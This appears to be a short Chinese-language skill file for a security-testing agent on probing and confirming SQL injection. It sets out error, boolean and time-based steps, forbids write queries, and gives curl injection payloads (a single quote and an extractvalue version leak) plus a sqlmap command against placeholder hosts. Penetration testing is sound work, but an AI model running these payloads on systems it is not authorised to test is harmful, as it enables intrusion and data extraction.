---
name: sqli
description: "SQL 注入探测与只读验证"
---

# SQL 注入检测与验证

- **报错 → 布尔 → 延时由浅入深**：先用单引号/反斜杠观察数据库报错特征，再比对 `1=1`/`1=2` 布尔差异或时间延迟。
- **遇过滤先绕，严禁写库**：仅允许 `SELECT` 只读提取版本或单条数据，严禁 `DROP`/`UPDATE`/`DELETE`。

```bash
curl -s -m 8 "http://<HOST>:<PORT>/api/items?id=1'" -H "Accept: application/json"
curl -s -m 8 "http://<HOST>:<PORT>/api/items?id=1%20AND%20extractvalue(1,concat(0x7e,version()))"
# 已知注入点可用 sqlmap 定向只读确认（--batch --current-db，限 --level 2）
sqlmap -u "http://<HOST>:<PORT>/api/items?id=1" --batch --current-db --level 2 --risk 1
```
- **判据**：返回明确 SQL 语法报错、稳定布尔差异，或提取出数据库版本/库名。

